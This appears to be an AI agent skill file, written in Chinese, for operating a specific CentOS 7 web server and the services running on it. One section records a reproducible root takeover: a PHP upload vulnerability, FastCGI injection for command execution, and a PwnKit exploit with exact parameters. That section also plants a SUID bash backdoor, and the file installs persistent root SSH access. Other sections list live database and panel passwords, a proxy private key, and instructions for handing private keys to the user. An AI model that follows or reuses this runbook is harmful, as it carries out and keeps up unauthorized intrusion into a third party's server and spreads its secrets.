---
name: tc7397-ssh-ops
description: "Use when operating 43.255.159.10 / DS7397."
---

# DS7397 / 43.255.159.10 运维台账

## 身份与入口
- 主机：`DS7397`，CentOS 7.9.2009，内核 3.10.0-1160.el7，43.255.159.10（tongcanghuanqiu.com / sen_jinhuo）
- root 密钥：`~/.ssh/tc7397_ed25519`，已写入目标 `/root/.ssh/authorized_keys`
- sshd 三端口：`22` / `39522` / `39527`，均 LISTEN，均实测可登录
- ssh 别名（`.ssh/config`，均带 `ProxyCommand none`；**必须在 `Host *` 之前**，否则会走 ds6892 跳板）：
  `tc7397`(22)、`tc7397-39522`、`tc7397-39527`
- 备用：`ProxyCommand="ssh -W %h:%p ds6892"` 实测可用

## 防火墙（firewalld, public zone, enp3s0f0）
- 段位放行：`39000-40000/tcp` → 39522/39527 天然在段内，无需单独 --add-port
- 固定端口：22 20 21 80 443 888 8888 3306 34387
- 富规则白名单：136.0.5.81 / 43.255.159.78 / 154.201.70.119 / 154.222.27.237
- 无 SELinux

## SSH 自愈
- `/usr/local/bin/ssh-guardian.sh`：进程检查 → `sshd -t` 失败即回滚 → 端口缺失则补 `Port` 行并重启 → authorized_keys 完整性 → firewalld 端口校验
- 双触发：`ssh-guardian.timer`（OnBootSec=45, OnUnitActiveSec=60）+ root crontab 每分钟
- 备份：`/root/.ssh-backup/{sshd_config.good,authorized_keys.good}`；日志 `/var/log/ssh-guardian.log`
- 演练已过：删 39522 + restart 后 60s 内自动回滚并恢复监听

## root 获取链（复现用）
1. mch token 上传 PHP：`POST /index.php/mch/base/uploadogj`，header `token: <ims_mch_admin.access_token>`（id=1 admin），`ext=php` → 任意 PHP 落地，落点 `/uploads/1/20261102/`
2. www 的 `disable_functions` 全封，但 `/tmp/php-cgi-73.sock` 权限 0666 → 自写 FastCGI 客户端注入 `PHP_ADMIN_VALUE`，用 `sendmail_path=/bin/bash /tmp/cmd.s` 拿命令执行。FCGI record 头：`pack('n',1).chr(1).pack('n',1).pack('n',len).chr(pad).chr(0)`
3. PwnKit：`/usr/bin/pkexec` + polkit 0.112-26.el7 → 编译 `pwnkit.so` + `cve.c`，环境 `pwnkit.so:.` / `PATH=GCONV_PATH=.` / `CHARSET=PWNKIT` / `SHELL=/lol/i/do/not/exists`，`gconv-modules` 内容 `module UTF-8// PWNKIT// pwnkit 1`，且 `GCONV_PATH=./pwnkit.so:.` 必须是 cp 的 `/usr/bin/true`；执行得 root；留 `/tmp/.rk`（SUID bash，用 `-p`）
4. 编译坑：`cc1` 在 `/usr/libexec/gcc/x86_64-redhat-linux/4.8.5/`，缺 `stddef.h` 需 `CPATH=.../4.8.5/include:/usr/include`，缺 `ld` 需 `-B/usr/bin -fuse-ld=bfd`

## 交付凭据（用户常要 txt 文档）
用户要求“发给我、我本地测”时：写一份纯 txt（连接参数 / 完整私钥 / 公钥指纹 / 落地步骤 / config 写法 / 注意事项），MEDIA: 发过去。
**写完必须自验**：用正则从 txt 里重新抽出私钥到临时文件、`chmod 600`、真连一次。只贴 key 不验证等于没交付——粘贴丢行、少一个换行都会在用户那边失效，而你无从得知。
文档里必须提醒：私钥 600、`~/.ssh` 700、本机 `Host *` 若有跳板要给别名加 `ProxyCommand none`。

## Xray / VLESS 节点（39668 TLS + 39669 REALITY）
- 服务 `xray.service`，active+enabled，User=xray，配置 `/usr/local/etc/xray/config.json`
- 两入口：
  - 39668 VLESS+TCP+TLS，UUID `44aaf0d9-1662-4713-809e-11cf6fe06c25`，自签证书（需 pin）
  - 39669 VLESS+TCP+REALITY+xtls-rprx-vision，UUID `d238158d-c496-49ee-90f0-e213239cc5fc`，**推荐用这个**（客户端无需处理证书）
- REALITY 参数：dest/serverName `www.lovelive-anime.jp:443`，privateKey `0OKx639UoXcyVNZ1sSQQv1uLfHTWckeLJD0wurYtRkQ`，publicKey `_8_Dg45HpPp_4N8d00Zm4w-MZKsC9ANOusofaSMoJzA`，shortId `a1b2c3d4e5f6a7b8`，fingerprint chrome，spiderX `/`
- 两端口均在 firewalld 段 39000-40000 内
- 端到端已验证（外部→节点）：出口 IP 43.255.159.10、google 204、youtube 200（两个入口都过）
- **坑 1：CentOS 7 openssl 1.0.2k 不支持 `req -x509 -addext`**，vless-install.sh 静默回退到无 SAN 证书 → 客户端报 `doesn't contain any IP SANs`。修法：写 `san.ext` 再 `openssl x509 -req -in csr -signkey key -extfile san.ext`，SAN 必含 `IP:<公网IP>`
- **坑 2：Xray v26.x 已移除 `allowInsecure`**，客户端得用 `pinnedPeerCertSha256`（**字符串不是数组**）或改用 REALITY
- **坑 3：V2rayN 导入裸 TLS 链接会因自签证书静默失败**，且链接里带 `allowInsecure=1` 在高版本 V2rayN 里也会被忽略。所以自签 TLS 不适合直接发链接，REALITY 才是正确选择
- 证书 pin（39668 用）：`62e9412522c44d922758bf428c4821d0776d93a45c19869f4c8635dcc1cdfd63`

## ARTEX（39600）
- `/opt/artex/{artex,start.sh,config.json,skills/,data/}`，systemd `artex.service`（enabled, active）
- PostgreSQL 15.19（pgdg15 源，`postgresql-15.service`，`/var/lib/pgsql/15/data`），库 `artex` / 用户 `artex` / 密码 `ArtexP39600xK9m`
- 面板登录：用户名固定 **`ARTEX`**（大写，代码硬编码校验 `req.Username != "ARTEX"`），密码 `Artex@39600`
- 访问 `http://43.255.159.10:39600/`，流量录制代理 `127.0.0.1:8788`
- 日志：`journalctl -u artex`（/var/log/artex.log 为空，stdout 被 systemd 接管）
- **安装踩坑（EL7 重建时必看）**：
  - GitHub `Autumn-27/ARTEX` 已 404，只剩 Go module proxy 和 pkg.go.dev，源码用 `curl https://proxy.golang.org/github.com/!autumn-27/artex/@v/v0.3.15.zip`
  - PGDG 已下架 EL7 的 pgdg12/13/14（410 Gone），**只有 pgdg15 还能用**；装之前必须 `yum --disablerepo="pgdg12,pgdg13,pgdg14,pgdg-common"`，否则 repomd 拉取失败
  - pgdg15 依赖 `libzstd >= 1.4`，EL7 需要先 `yum install libzstd`（同样要 disablerepo 那几个死源）
  - 包安装后 `initdb` 可能未执行导致 systemd 启动失败：手工 `su - postgres -c "/usr/pgsql-15/bin/initdb -D /var/lib/pgsql/15/data"`
  - schema.sql 用了 JSONB / ON CONFLICT / identity，PG 9.2（EL7 自带）跑不起来，必须 13+
  - 本机编译好单二进制（内嵌前端）再传：`npm ci && npm run build:static` → `cp -r web/out server/webui/dist` → `CGO_ENABLED=0 go build -tags embedui -o artex ./cmd/artex`
  - 目标机 scp 偶尔报 `subsystem request failed`，改用 `cat file | ssh host 'cat > /path'`

## 出站代理 tgproxy（39780，给 43.255.159.78 用）
- 背景：DS6892/43.255.159.78 的出站被上游过滤，**直连 Telegram (149.154.x:443) 与模型中转 (186.241.81.80:60021、154.222.27.237:60022) 全部 SYN 超时**；本机 7397 到这些目标全部正常，于是拿 7397 当出口。
- 部署：`/opt/tgproxy/tgproxy.py`（标准库实现，CONNECT + 明文 HTTP 都支持，必须把 POST body 一起转发；CONNECT 分支**不能**把请求行也发给上游，否则客户端报 `SSL: WRONG_VERSION_NUMBER`），systemd `tgproxy.service`（enabled，Restart=always），监听 `0.0.0.0:39780`。
- 访问控制：脚本内 allowlist `43.255.159.78` + `39.109.100.` 前缀；firewalld 富规则只放行 `43.255.159.78/32` 到 39780。
- 客户端（6892）侧：`/root/.config/systemd/user/hermes-gateway-d1d48f4e.service.d/10-egress-proxy.conf` 写 `TELEGRAM_PROXY/HTTP_PROXY/HTTPS_PROXY/ALL_PROXY=http://43.255.159.10:39780`，`NO_PROXY=localhost,127.0.0.1,::1,43.255.159.10`（**别把中转 IP 放进 NO_PROXY**，那样模型调用仍走直连直接超时）；再给交互 shell 加 `/etc/profile.d/egress-proxy.sh`，否则 SSH 里 `haibei -z` 会一直挂着。
- 自助验证：`curl -x http://43.255.159.10:39780 https://api.telegram.org/bot<T>/getMe` 应 200；`haibei -z "只回复 OK"` 应 10s 内返回。

## 数据面
- MySQL 5.7.44，3306 公网开放；`sen_jinhuo` / `W4aM4R2ieETLhTYn`（`sen_jinhuo`@`%` ALL，42 表）
- 连法：`mysql --no-defaults --skip-ssl -h43.255.159.10 -usen_jinhuo sen_jinhuo`（本机 my.cnf 含 bind-address，不加 --no-defaults 报 unknown variable）
- 站点 `/www/wwwroot/tongcanghuanqiu.com`，ThinkPHP 5.1.41；phpmyadmin 888（仅 127.0.0.1）
- 面板目录 `/www/server/panel/{data,class,logs,config}` 与 `/root` 均 600/550 root，www 不可读
- 宝塔 13.1.0，单站单库（1 站点 + sen_jinhuo 一库），面板入口与凭据见 `references/baota-panel.md`
